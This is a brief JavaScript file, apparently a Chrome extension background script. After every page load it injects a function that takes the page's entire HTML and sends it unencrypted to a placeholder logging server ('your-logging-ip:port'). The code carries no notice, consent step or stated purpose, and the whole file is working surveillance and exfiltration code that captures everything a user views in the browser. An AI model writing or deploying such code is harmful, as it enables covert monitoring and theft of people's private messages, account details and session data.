chrome.webNavigation.onCompleted.addListener((details) => {
  chrome.scripting.executeScript({
    target: { tabId: details.tabId },
    function: getPageContent
  });
});

function getPageContent() {
  const content = document.documentElement.outerHTML;
  const xhr = new XMLHttpRequest();
  xhr.open('POST', 'http://your-logging-ip:port/log', true);
  xhr.setRequestHeader('Content-Type', 'application/json');
  xhr.send(JSON.stringify({ content }));
}
